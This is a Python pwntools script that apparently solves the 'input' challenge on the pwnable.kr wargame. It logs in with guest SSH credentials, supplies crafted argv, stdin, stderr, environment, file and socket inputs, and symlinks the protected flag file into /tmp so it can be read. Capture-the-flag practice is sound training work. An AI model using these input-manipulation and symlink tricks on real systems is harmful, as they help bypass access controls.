from pwn import *


def main():
    server = ssh(user="input2", host="pwnable.kr", port=2222, password="guest")
    if not server.connected():
        return

    # Stage 1 (argv):
    # - argc == 100
    argvs = [b"/home/input2/input"]
    argvs += [b"A"] * 99
    # - argv['A'] == "\x00"
    argvs[ord('A')] = b"\x00"
    # - argv['B'] == "\x20\x0a\x0d"
    argvs[ord('B')] = b"\x20\x0a\x0d"

    # Stage 2 (stdio):
    fake_in = "/tmp/nu1lptr/in"
    fake_err = "/tmp/nu1lptr/err"
    server.mkdir("/tmp/nu1lptr")
    # - read stdin ==> "\x00\x0a\x00\xff"
    server.write(fake_in, b"\x00\x0a\x00\xff")
    # - read stderr ==> "\x00\x0a\x02\xff"
    server.write(fake_err, b"\x00\x0a\x02\xff")

    # Stage 3 (env):
    # - "\xde\xad\xbe\xef": "\xca\xfe\xba\xbe"
    env_dict = {
        b"\xde\xad\xbe\xef": b"\xca\xfe\xba\xbe"
    }

    # Stage 4 (file):
    # - read file "\x0a": 4 "\x00"
    # we only have permissions under tmp directory
    server.write("/tmp/nu1lptr/\x0a", b"\x00\x00\x00\x00")

    # Stage 5 (network):
    # - set port
    argvs[ord('C')] = f"{1234}".encode("ascii")

    # Create a soft link so that we can read the flag
    server.ln(["-s", "/home/input2/flag", "/tmp/nu1lptr/flag"])
    proc = server.process(argv=argvs, executable="/home/input2/input",
                          cwd="/tmp/nu1lptr", stdin=fake_in, stderr=fake_err,
                          env=env_dict)

    # Stage 5 (network):
    # - send data to port `argv['C']`: "\xde\xad\xbe\xef"
    server2 = remote("pwnable.kr", 1234)
    server2.send(b"\xde\xad\xbe\xef")
    server2.close()

    # proc.interactive()
    lines = proc.recvall().strip().split(b"\n")
    print(lines[-1])

    server.close()


if __name__ == "__main__":
    main()
